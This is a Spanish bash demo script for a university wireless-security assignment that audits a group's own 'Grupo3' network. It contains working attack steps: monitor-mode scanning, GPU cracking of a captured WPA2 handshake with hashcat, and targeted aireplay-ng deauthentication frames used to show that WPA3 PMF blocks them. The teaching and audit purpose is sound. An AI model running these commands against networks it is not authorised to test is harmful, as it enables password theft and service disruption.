#!/usr/bin/env bash
# =============================================================================
#  DEMO MP7a — Auditoría WPA2-PSK y defensa WPA3  (uso en defensa/presentación)
#  Seguro y reproducible: NO modifica la configuración de la red.
#  Alcance: SOLO la red propia Grupo3 (autorizada).  Uso: ./demo_mp7a.sh [opción]
# =============================================================================
set -u
BASE="/home/emilio/Escritorio/Redes Inalambricas/MP7/MP7a"
BSSID_24=10:5A:95:4F:90:0A      # Grupo3 2.4 GHz
BSSID_5G=10:5A:95:4F:90:0B      # Grupo3 5 GHz
HASH="$BASE/capturas/grupo3.22000"
CAP="$BASE/capturas/handshake_grupo3.cap"
SSID_BASE=Grupo3

c_g=$'\e[32m'; c_b=$'\e[34m'; c_y=$'\e[33m'; c_r=$'\e[31m'; c_0=$'\e[0m'
hdr(){ echo; echo "${c_b}========================================================${c_0}";
       echo "${c_b}  $*${c_0}"; echo "${c_b}========================================================${c_0}"; }
pause(){ echo; read -rp "${c_y}[Enter para continuar]${c_0} " _; }

# Resuelve el adaptador T2U (RTL8821AU) por driver (los nombres bailan entre arranques)
iface(){
  local d drv
  for d in /sys/class/net/*; do
    drv=$(basename "$(readlink -f "$d/device/driver" 2>/dev/null)" 2>/dev/null)
    [ "$drv" = rtl8821au ] && { basename "$d"; return 0; }
  done
  return 1
}
mon_up(){ local IF=$1
  sudo ip link set "$IF" down 2>/dev/null
  sudo iw dev "$IF" set type monitor 2>/dev/null
  sudo ip link set "$IF" up 2>/dev/null
  sudo iw dev "$IF" set power_save off 2>/dev/null   # OBLIGATORIO para RX del RTL8821AU
}

check_env(){
  hdr "0 · Comprobación del entorno"
  echo "Kernel : $(uname -r)"
  local IF; IF=$(iface) || { echo "${c_r}No se encontró el adaptador RTL8821AU (T2U). Conéctalo.${c_0}"; return 1; }
  echo "Adaptador T2U : ${c_g}$IF${c_0} (driver rtl8821au)"
  [ -f "$HASH" ] && echo "Hash guardado : ${c_g}OK${c_0}  ($HASH)" || echo "${c_r}Falta $HASH${c_0}"
  [ -f "$CAP" ]  && echo "Captura HS    : ${c_g}OK${c_0}  ($CAP)" || echo "${c_r}Falta $CAP${c_0}"
  command -v hashcat >/dev/null && echo "hashcat : ${c_g}$(hashcat --version 2>/dev/null)${c_0}" || echo "${c_r}hashcat no instalado${c_0}"
  return 0
}

demo_recon(){
  hdr "1 · Reconocimiento — ¿cómo está AHORA Grupo3?"
  local IF; IF=$(iface) || { echo "${c_r}Sin adaptador.${c_0}"; return; }
  mon_up "$IF"
  echo "Escaneando 2.4+5 GHz (15 s)…  (esperamos ver Grupo3 ya en WPA3-SAE)"
  local T; T=$(mktemp -d)
  sudo timeout 15 airodump-ng "$IF" --band abg --output-format csv -w "$T/s" >/dev/null 2>&1
  echo; printf "%-18s %-5s %-14s %-6s %s\n" BSSID CH ENC AUTH ESSID
  awk -F', ' 'length($1)==17 && $1 ~ /:/ {printf "%-18s %-5s %-14s %-6s %s\n",$1,$4,$6,$8,$14}' "$T"/s-01.csv 2>/dev/null \
      | grep -iE '5A:95:4F:90:0'
  rm -rf "$T"
  echo; echo "${c_g}Lectura:${c_0} AUTH=SAE y ENC con WPA3 ⇒ el endurecimiento está activo."
}

demo_handshake(){
  hdr "2 · Evidencia — el 4-way handshake capturado (WPA2)"
  [ -f "$CAP" ] || { echo "${c_r}No existe $CAP${c_0}"; return; }
  echo "Mensajes EAPOL-Key en la captura:"
  if command -v tshark >/dev/null; then
    tshark -r "$CAP" -Y eapol 2>/dev/null | sed 's/^/   /' | head -8
    echo "   Total EAPOL: $(tshark -r "$CAP" -Y eapol 2>/dev/null | wc -l)"
  fi
  echo; echo "Validación con aircrack-ng:"
  echo xxxx | aircrack-ng "$CAP" 2>/dev/null | grep -iE 'handshake|Grupo3' | sed 's/^/   /' | head
  echo; echo "${c_g}Lectura:${c_0} 4/4 EAPOL ⇒ handshake completo y apto para ataque offline."
}

demo_crack(){
  hdr "3 · Cracking EN VIVO del hash guardado (GPU)"
  [ -f "$HASH" ] || { echo "${c_r}No existe $HASH${c_0}"; return; }
  command -v hashcat >/dev/null || { echo "${c_r}hashcat no disponible${c_0}"; return; }
  echo "Ataque híbrido (-a 6): base='${SSID_BASE}' (fichero) + 3 minúsculas (?l?l?l)."
  echo "Con --potfile-disable para mostrar el crackeo desde cero (la GPU tarda unos segundos en iniciar)."
  echo
  local T; T=$(mktemp -d); echo "$SSID_BASE" > "$T/base.txt"
  sudo hashcat -m 22000 -a 6 "$HASH" "$T/base.txt" '?l?l?l' \
       --potfile-disable --status --status-timer=3 -w 3 --force 2>/dev/null \
       | tee "$T/log.txt" | grep -iE 'Recovered|Speed\.#|Status\.|Candidates' | head -20
  echo
  echo "Contraseña recuperada:"
  local PSK; PSK=$(grep -a 'WPA\*02\*' "$T/log.txt" | grep -a ':' | tail -1 | sed 's/.*://')
  echo "   ${c_g}PSK = ${PSK:-<no crackeada>}${c_0}"
  rm -rf "$T"
  echo "${c_g}Lectura:${c_0} la PSK se deriva del SSID ⇒ cae de inmediato. Ese es el hallazgo."
}

demo_pmf(){
  hdr "4 · Defensa WPA3 — el deauth es DESCARTADO por PMF"
  local IF; IF=$(iface) || { echo "${c_r}Sin adaptador.${c_0}"; return; }
  mon_up "$IF"; sudo iw dev "$IF" set channel 149 2>/dev/null
  echo "Buscando un cliente conectado a Grupo3 (5 GHz)…"
  local T; T=$(mktemp -d)
  sudo timeout 10 airodump-ng "$IF" -c 149 --bssid "$BSSID_5G" --output-format csv -w "$T/c" >/dev/null 2>&1
  local CLI
  CLI=$(awk -F', ' '/^Station MAC/{s=1;next} s && length($1)==17 {print $1}' "$T"/c-01.csv 2>/dev/null | head -1)
  if [ -z "$CLI" ]; then
    echo "${c_y}No hay clientes conectados ahora. Conecta un dispositivo a Grupo3 y reintenta.${c_0}"; rm -rf "$T"; return
  fi
  echo "Cliente objetivo: ${c_g}$CLI${c_0}"
  sudo airodump-ng "$IF" -c 149 --bssid "$BSSID_5G" -w "$T/cap" --output-format pcap >/dev/null 2>&1 &
  local AD=$!; sleep 6
  local A; A=$(tshark -r "$T"/cap-01.cap -Y "wlan.addr==$CLI" 2>/dev/null | wc -l)
  echo "Tramas del cliente ANTES del ataque: $A"
  echo "${c_r}>>> Enviando deauth dirigido…${c_0}"
  sudo aireplay-ng --deauth 10 -a "$BSSID_5G" -c "$CLI" "$IF" >/dev/null 2>&1
  sleep 8
  local B E; B=$(tshark -r "$T"/cap-01.cap -Y "wlan.addr==$CLI" 2>/dev/null | wc -l)
  E=$(tshark -r "$T"/cap-01.cap -Y eapol 2>/dev/null | wc -l)
  sudo kill -INT "$AD" 2>/dev/null; sleep 1; sudo pkill -9 airodump-ng 2>/dev/null
  echo "Tramas del cliente DESPUÉS: $B   (reconexiones EAPOL: $E)"
  if [ "$B" -gt "$A" ]; then
    echo "${c_g}Lectura: el cliente siguió transmitiendo y no se reconectó ⇒ PMF descartó el deauth.${c_0}"
  else
    echo "${c_y}El cliente no generó tráfico; pídele que navegue y repite para verlo claro.${c_0}"
  fi
  rm -rf "$T"
}

cleanup(){ local IF; IF=$(iface) && { sudo pkill -9 airodump-ng reaver 2>/dev/null;
  sudo ip link set "$IF" down 2>/dev/null; sudo iw dev "$IF" set type managed 2>/dev/null;
  sudo ip link set "$IF" up 2>/dev/null; }; }

menu(){
  while true; do
    hdr "DEMO MP7a — menú"
    cat <<EOF
  1) Reconocimiento (Grupo3 ahora es WPA3)
  2) Evidencia del handshake capturado
  3) Cracking en vivo del hash (GPU)
  4) Defensa WPA3: deauth descartado por PMF
  5) Todo en secuencia (1→2→3→4)
  0) Salir
EOF
    read -rp "Opción: " op
    case "$op" in
      1) demo_recon; pause;;
      2) demo_handshake; pause;;
      3) demo_crack; pause;;
      4) demo_pmf; pause;;
      5) check_env; demo_recon; pause; demo_handshake; pause; demo_crack; pause; demo_pmf; pause;;
      0) cleanup; echo "Listo."; exit 0;;
      *) echo "Opción inválida";;
    esac
  done
}

trap cleanup EXIT
check_env || exit 1
case "${1:-menu}" in
  recon) demo_recon;;
  handshake) demo_handshake;;
  crack) demo_crack;;
  pmf) demo_pmf;;
  all) demo_recon; demo_handshake; demo_crack; demo_pmf;;
  menu|*) menu;;
esac
